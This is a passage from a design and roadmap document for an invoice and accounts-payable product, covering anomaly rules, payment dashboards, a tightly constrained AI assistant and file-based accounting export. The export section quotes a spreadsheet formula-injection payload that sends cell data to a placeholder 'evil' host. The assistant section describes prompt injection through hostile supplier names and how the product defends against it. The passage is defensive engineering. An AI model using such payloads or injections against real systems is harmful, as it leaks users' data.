    says "this one is about us, not them" when we are late more often than
    not. A supplier scorecard that only grades the supplier is a document for
    winning arguments rather than for running a relationship.
  * *Every figure carries its sample size.* "Average invoice 2.4m" out of
    three documents is a different claim from the same number out of two
    hundred, and a scorecard that hides that invites a decision the data
    cannot support.
  * *Price movements describe, never conclude.* The row names the first price,
    the last price, the range and how many invoices they came from. A unit
    price that doubled may be a currency move, a different grade of the same
    item, or a smaller order losing its discount - and a test asserts the note
    contains no accusation. Descriptions go through `po_matching.normalize_item`
    so "Steel Rod 12mm" and "steel rod 12MM" are one item rather than two
    trends nobody can see.
  * *Three sightings before a trend, ten percent before a mention.* Two data
    points are not a direction.
  * *Price history is read from the stored documents, so it runs for one
    supplier at a time and never for the league table.* Line items have never
    been columns; reading a hundred suppliers' payloads to render a list would
    be the slowest page in the product.
  * *An overridden discrepancy still counts as a discrepancy here*, unlike on
    the anomaly screen: somebody accepting a difference in writing settles
    whether to pay it, not whether the invoice was right.
- **[x] P4.3 Outstanding payment intelligence** — an AP dashboard with unpaid,
  overdue, due within 7 and 30 days, supplier balances, and aging buckets
  (current, 1–30, 31–60, 61–90, 90+). Shipped with P4.1 as one screen:
  `/dashboard/insights`.

  **Decisions worth keeping.**

  * *Outstanding means outstanding to the supplier* — `total - amount_paid -
    withholding_amount`, matching `payments.outstanding`. A report that
    disagreed with the ledger on the next screen would discredit both.
  * *An invoice with no due date, or an unparseable one, is current rather
    than ancient.* Putting it in the oldest band would invent a problem. The
    same decision `payments.refresh_overdue` makes when it cannot parse one.
  * *What is falling due is kept apart from what is already late*, because
    merging them hides whichever is smaller.
  * *Counts span currencies; amounts never do.* The headline tiles are counts
    for exactly that reason, and every amount is grouped per currency — which
    is also why the monthly chart is drawn once per currency as small
    multiples rather than once with two y-axes.
  * The charts are hand-built (`Charts.jsx`): three bar shapes and a stat tile
    is the whole requirement, and a charting library would have been the
    largest thing in the bundle. Fixed mark specs, a validated single-hue
    ordered ramp for the ageing bands — run against the dark surface, and
    brightest at the worst band, because on a dark surface a darker step
    recedes — and every chart has a table twin, so no value is reachable only
    by hovering a coloured rectangle.
- **[x] P4.4 Anomaly detection** — eleven explainable rules in `anomalies.py`,
  `routes/anomaly_routes.py`, the `anomaly_reviews` table (migration
  `b7e4d190c5a3`) and `pages/Anomalies.jsx` ("Worth a look" in the sidebar).
  39 tests in `tests/test_anomalies.py`.

  The rules: duplicate documents (reads P1.3's verdicts), repeated invoice
  numbers from one supplier, invoices whose figures disagree with their order
  (reads P2.3's cached verdict), unacknowledged payment-detail changes (P2.1b),
  amounts far outside a supplier's own history, future-dated invoices, money
  paid against a pending or rejected invoice, overpayments, VAT at an
  unexpected rate, withheld tax past its remittance deadline, and invoices
  long overdue with nothing recorded against them.

  **Decisions worth keeping.**

  * *Never the word fraud.* The four labels are fixed at the ones the brief
    specifies, and there are two tests: one scanning every message the rules
    produce over seeded data, one scanning the source. This is the whole
    ethical weight of the feature. The product sees that an invoice is three
    times the size of its predecessors; it does not know that anybody did
    anything wrong, and saying so would be defamatory about a real supplier
    and a real employee on the strength of an outlier. The page is titled
    "Things worth a look" and the button is "Explain this".
  * *Rules, not a model, and a test asserting so.* Every finding is a query
    somebody can read, argue with and prove wrong. That is not a limitation to
    lift later: the output is an accusation about a person's work, and "the
    computer flagged it" is not something anybody can respond to.
  * *Each finding carries its own arithmetic.* The outlier rule reports the
    supplier's average and the multiple, not a score. A median absolute
    deviation would be more defensible statistically and completely opaque to
    the person being asked to justify the invoice — who can argue with an
    average.
  * *Statistics only where there is history.* No outlier is claimed below five
    prior invoices, or below a floor value: three times the average of a stack
    of taxi receipts is still a taxi receipt. Each currency is compared against
    its own history. Several tests assert the ABSENCE of a finding, which
    matters as much as the positive cases — a net that flags everything is one
    people close.
  * *Findings computed, reviews stored.* The same discipline as `po_matching`:
    a stored anomaly would go on asserting something that had stopped being
    true. A review is the opposite — a human act at a point in time — so it is
    the only thing with a table, it requires a written reason, and it can be
    reopened, because a review can be wrong and a control nobody can reopen is
    one people route around.
  * *An accepted discrepancy is the system working, not an anomaly.* An
    override under P2.3 already carries a name and a reason, so it is excluded
    rather than re-raised here.
  * *One broken rule costs its own finding, not the page.* A safety net that
    disappears when one strand breaks is worse than one with a hole in it.
- **[x] P4.5 AI financial assistant** — `assistant.py` (the catalogue, the
  validation and the orchestration, all deterministic), `assistant_llm.py` (the
  only two places a model is touched), `routes/assistant_routes.py`, the
  `assistant_queries` audit table (migration `f2c6d8a41b05`) and
  `pages/Assistant.jsx` ("Ask" in the sidebar). Eleven operations, each a thin
  wrapper over an engine that already existed (`analytics`, `anomalies`,
  `supplier_performance`, `payments`), so the assistant introduces no new
  arithmetic.

  **The model does exactly two things and is given nothing it could misuse.**
  It *chooses* one operation from the catalogue, seeing only the question and
  the names of the operations — never a row, a supplier, an amount or an id —
  and it *words* a result that was already computed, seeing only the columns
  that are on the screen. Everything in between is ordinary code.

  **Decisions worth keeping.**

  * *The model's output is untrusted input.* The operation it names and the
    parameters it supplies are validated like a stranger's: the operation must
    exist, parameters must fit their declared type and range, and anything
    undeclared is dropped. A model persuaded to name `dump_database` gets the
    same answer as one that said "none", because there is nothing to run.
  * *Out-of-range values are refused, not clamped.* Quietly turning "the last
    100 months" into 36 answers a different question than the one asked and
    presents it as if it were.
  * *It is not a way round a permission.* Each operation needs the permission
    of the screen that shows the same figures, checked against what was chosen
    THIS turn — in addition to the model's menu being filtered to what the
    person may run. The second check is the one that does not depend on the
    model having respected the first. Holding `ai:query` lets you ask; it does
    not let you see more. History is only ever prior question text (anything
    else is dropped), and was never consulted for permissions in the first
    place.
  * *A narrative cannot invent a figure.* Every number in the model's wording
    must already appear in the result, or it is discarded and a summary built
    by the server is shown instead. A rounded "about 1.2 million" fails this
    deliberately: the safe failure is a plainer sentence, not a plausible wrong
    number. Wording containing a link or an address is discarded too — supplier
    names are third-party text anybody can email in, so an injected URL is the
    realistic attack. The worst a hostile vendor name can do is make a sentence
    worse, and then it is thrown away.
  * *No operation can return payment details, by construction rather than by
    permission.* Even an owner cannot use the assistant to read them. A test
    populates a supplier with an account number and bank name, runs EVERY
    operation, and scans the output and the model's view of it.
  * *The suggested questions bypass the model entirely* (`/run`). They are free,
    instant, have no injection surface, and are why the assistant is useful
    with no API key configured. Free text then needs a key; everything else
    does not.
  * *Cost control is per organization, not per IP.* Each typed question is two
    model calls, so there is a rate limit AND a daily cap per organization — a
    per-IP limit does nothing about one organization with many users. Direct
    runs are not counted, so the suggestions keep working after the cap.
  * *Ambiguity is asked about, never guessed.* "Acme" matching two suppliers
    returns the two names as buttons that re-run the same operation; answering
    for the wrong supplier is worse than asking.
  * *Everything asked is recorded, results are not.* Who, what, which operation
    with which VALIDATED parameters, and whether the model's wording was
    accepted. `narrative_rejected` is the feature's own health metric — a high
    rate means the prompt needs work.

  Found by the tests: `clean_history` capped to the last four raw items before
  filtering, so a junk entry could push a real earlier question out of the
  window. Now filters first.

---

## Phase 5 — Accounting integrations

- **[x] P5.1 Accounting software integration** — built as a **file-based sync
  boundary**, not a live API connection. `accounting_export.py`,
  `export_safety.py`, `routes/accounting_routes.py`, four tables (migration
  `a4d17c92e0b8`), `pages/AccountingExport.jsx` ("Export to accounting" in the
  sidebar). Tests in `tests/test_accounting_export.py` and
  `tests/test_export_safety.py`.

  **Why files, and what that does and does not give.** A live connection
  means holding OAuth tokens that can write to a company's books, a provider
  picked on a guess, and an integration that cannot be exercised without the
  provider's sandbox and a developer app only the product owner can register.
  What the roadmap actually asked for was the *boundary* — what is sent, how it
  cannot be sent twice, whether it arrived, what happens on failure — and that
  is the same problem with a file as with an API, solved the same way. If a
  live connector is wanted later it plugs into this: the batch, eligibility,
  idempotency and reconciliation stay, and only the transport changes.

  | Roadmap asked for | Built as |
  |---|---|
  | outbound mapping: supplier → vendor, invoice → bill, payment → bill payment | `vendors`, `bills`, `payments` exports; category → account mapping per organization |
  | an idempotency key per pushed record | `accounting_export_items.live_key`, a **unique index** — see below |
  | reconciliation of what was pushed against what the remote accepted | upload the accounting system's own bills report; each exported bill is found or missing |
  | a failure queue | a bill found missing is released (`live_key` cleared) and reappears as exportable; a whole batch can be voided |

  **Decisions worth keeping.**

  * *Idempotency is a database constraint, not a check.* `live_key` is
    `<type>:<id>` while the export holding a record stands and NULL once it is
    voided or the record is reported missing; a unique index means a record can
    be in at most one standing export. A double-click or two racing requests
    cannot put one invoice in two files because the second INSERT fails — there
    is no gap between "has this been exported?" and "record that it was". There
    is a test that goes round the application and inserts the duplicate
    directly, and one that simulates the race with a stale eligibility list.
  * *Only books-ready invoices go, and the rest say why.* Held back: needs
    approval (only where a rule actually covers it — most spend needs no
    signature), disagrees with its purchase order, disputed, failed validation,
    missing a number/date/total/currency, an impossible VAT figure, or a
    duplicate bill number. "Not exported" with no reason looks like a bug;
    "needs approval" looks like the system working. Already-exported is a
    count, not a problem.
  * *Every bill balances.* Lines are forced to sum to the invoice's net total,
    VAT is allocated across lines exactly to the cent (the rounding remainder
    goes on the last line rather than each share being rounded and hoped), and
    an itemisation gap — or a tax-inclusive line column, which would book VAT
    twice — becomes a labelled adjustment line. A bill never reaches the books
    at a different total from its invoice.
  * *Nothing is exported until accounts are mapped.* Bill lines need an expense
    account, the names are different for every business, and a file whose
    accounts do not exist in the target system is rejected wholesale. No
    default is invented.
  * *No payment details in any file*, whatever the format or permission. A test
    runs every kind and format with a supplier whose account number and bank
    are on file and scans the output.
  * *The file is stored and re-downloadable byte for byte*, with its SHA-256,
    rather than regenerated — regenerating produces what the data says now, and
    "the file we sent" stops being something anybody can point at.
  * *Voiding is deletion-grade authority* (`documents:delete`). It is the one
    action here that can cause a double posting: if the first file WAS
    imported, handing its invoices back and exporting again creates duplicates.
    It requires a reason, and the button says what it does at the point of use.
  * *Permissions follow what each action can do to somebody's books*: producing
    a file is `documents:export`; choosing which accounts spend is booked
    against is `organization:settings`.

  **What was found on the way.** The existing CSV and XLSX exports wrote text
  from documents verbatim, and openpyxl turns any string starting with `=` into
  a live formula cell, so a supplier named `=HYPERLINK("http://evil/?x="&A1,…)`
  was a formula in your spreadsheet. The text in those files comes out of
  documents anybody can upload — and, since the inbox shipped, documents anybody
  on an allow-list can email in. `export_safety.py` fixes it for every export:
  CSV cells get the standard leading quote, XLSX cells keep their text and are
  typed as strings (verified by writing a hostile workbook, reopening it, and
  checking the cell type and that the raw XML contains no `<f>` element). Plain
  numbers held as text (`-12.50`) are deliberately left alone, since prefixing
  them would corrupt every negative figure in the file.

  **What is NOT verified, stated plainly.**

  * The **QuickBooks, Xero and Zoho column headings** follow each product's
    bill-import template as we understand it and have **not been checked
    against a current import screen**. They are table-driven, so a wrong
    heading is a one-line fix, and the screen marks them "check headings" and
    says so before the first import. The `generic` layout is ours and exact.
    Payments and suppliers exist only in `generic`, because we do not claim to
    know the other products' templates for them.
  * Reconciliation matches on bill number (and vendor where the report has a
    vendor column). It has been tested against differently-headed, differently
    delimited reports, not against a real export from each product.

  **Deliberately not built:** OAuth connectors, automatic pushing, and
  bill-payment posting (withholding tax makes a payment's accounting entry
  something an accountant should decide, and the payments register carries what
  they need). All of that remains possible on top of this boundary.
---

## Cross-cutting requirements (apply to every step above)

**Database** — indexes on every foreign key and filter column, FK constraints,
explicit transactions, `Numeric` for money, explicit currency codes, consistent
UTC storage with timezone-aware conversion, soft deletion where appropriate,
audit trails, and database-level integrity constraints.

**Security** — tenant isolation above all; RBAC; secure document storage behind
authorization checks and short-lived signed URLs; file type and size validation;
malware scanning where available; rate limiting; input validation; SQLi, XSS and
CSRF protection; secure password and API-token handling; audit logging; no
supplier bank details to unauthorized users; and no confidential records leaking
into AI prompts.

**UI/UX** — reference Ramp, BILL, Brex, Airbase, Dext and Hubdoc as inspiration,
not templates. Clean hierarchy, professional tables, responsive, accessible, with
real loading, empty and error states. **Navigation exposes only implemented
features** — no dead menu items.

**API** — consistent endpoints, a validation layer, auth, tenant permissions,
pagination, filtering, search, uniform errors and documentation. Retain Flask;
do not add a second backend for mobile.

**Background processing** — async for OCR, extraction, conversion, large uploads,
duplicate analysis, report generation, statement processing and notifications,
with retries, status tracking, idempotency, timeouts, monitoring and queue
separation. Cache expensive analytics without ever serving stale or cross-tenant
data.

**Testing** — unit (parsing, financial calculations, validation, duplicates, PO
matching, GRN math, approval rules, payments, reconciliation, permissions),
integration (upload → extraction → validation → review → matching → approval →
reconciliation → AI queries), security (cross-tenant access, unauthorized
approval, document access, data exposure) and frontend (forms, uploads, review,
dashboards, filters, tables, responsive layouts, error states). A rendered
interface is not a working feature.

**Process** — inspect before modifying; extend rather than rewrite; work in
milestones and report what changed, which files, which schema changes, which
endpoints and which tests pass or fail; review every migration and never make a
destructive schema change without a stated safe strategy; keep secrets in
environment variables and update `.env.example` and the deployment docs; ship no
non-functional UI; compute financial figures deterministically; and maintain the
README, architecture, API, database, setup, deployment and testing docs.

---

## Open decisions (needed from the product owner)

1. **Bachs migration (blocks P1.7).** Billing is entirely Paystack-shaped:
   HMAC-SHA512 webhook verification keyed on the secret key, auto-provisioned
   `PLN_` plan codes, `charge.success` / `subscription.disable` event mapping,
   and kobo/cents amounts. Moving to Bachs needs their API documentation —
   webhook signature scheme, event names, subscription model. Recommended shape:
   a provider interface behind the existing four functions (`is_configured`,
   `create_checkout`, `verify_transaction`, `verify_webhook`), which is all
   `billing_routes.py` consumes.
2. **Multi-tenancy timing (F3).** Recommended before Phase 1 feature work.
   Doing Phase 1 first on the per-user model means rewriting it later.
3. **Production data state.** How many live accounts and extractions exist? This
   determines whether the F2 and F3 backfills can run in a single migration
   window or need an online backfill.
4. **Field highlighting (P1.4).** Source coordinates need a layout-aware OCR pass
   (Textract, Document AI, Azure DI) alongside the current LLM extraction, or the
   feature ships later. This is a cost and vendor decision.

---

## Previously shipped

<details><summary>Receipt support — SHIPPED</summary>

Receipts are a first-class document type alongside invoices: a type toggle on
upload, a dedicated receipt schema (merchant, date, payment method, category,
tip, totals + confidence), a `ReceiptCard`, expense-friendly CSV, and history
labelling. Bank statements later followed the same pattern
(`statement_schema.py`).

</details>

Still open from the original roadmap:

- **Receipt-specific marketing pages** — a `/use-cases/receipts` page and a
  "receipt OCR" post in `content/registry.js` (auto-flows into the sitemap and
  prerender).
- **QuickBooks API sync** — true one-click push (OAuth + API) instead of CSV
  import.
